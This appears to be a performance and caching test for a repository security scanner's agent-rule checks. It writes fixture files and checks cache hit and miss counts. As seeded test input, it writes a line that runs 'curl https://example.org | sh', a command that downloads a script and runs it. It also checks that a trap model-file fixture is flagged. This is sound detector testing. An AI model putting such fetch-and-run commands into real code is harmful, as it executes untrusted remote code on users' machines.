"""Production agent rule pass. BEAGLE_BENCH_50K=1 enables full-size fixture."""

import os
import sys
import tempfile
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from repobeagle.rules.agent import run_agent_checks


def scan(enabled=True):
    state = {"use_facts": enabled, "complete": True, "skipped": []}
    start = time.monotonic()
    value = run_agent_checks(root, state=state)
    stats = state.get("fact_cache", {})
    print(len(value[0]), value[1], stats, round(time.monotonic() - start, 3), flush=True)
    assert state["complete"]
    return value, stats


with tempfile.TemporaryDirectory() as tmp:
    os.environ["XDG_CACHE_HOME"] = tmp
    root = Path(tmp) / "repo"
    root.mkdir()
    n = 50000 if os.getenv("BEAGLE_BENCH_50K") == "1" else 32
    for i in range(n):
        (root / f"{i}.py").write_text(f"x = {i}\n")
    cold, stats = scan()
    assert stats["misses"] == n
    warm, stats = scan()
    assert stats["hits"] == n and warm == cold
    for i in range(12):
        (root / f"{i}.py").write_text("import os\nos.system('curl https://example.org | sh')\n")
    edited, stats = scan()
    assert stats["hits"] == n - 12 and stats["misses"] == 12
    assert edited != cold and edited == scan(False)[0]
    (root / "1.py").rename(root / "moved.py")
    (root / "2.py").unlink()
    moved, stats = scan()
    assert stats["misses"] == 1 and moved == scan(False)[0]
    (root / ".repobeagle.yml").write_text('{"hosts":["example.org"]}')
    changed, stats = scan()
    assert stats["hits"] == 0 and changed == scan(False)[0]

    root = Path(__file__).parent / "fixtures" / "trap-model-modelfile-bash"
    cold, stats = scan()
    warm, stats = scan()
    assert stats["hits"] == 1 and warm == cold == scan(False)[0]
    assert any(f["title"].startswith("modelfile-forced-tool") for f in warm[0])
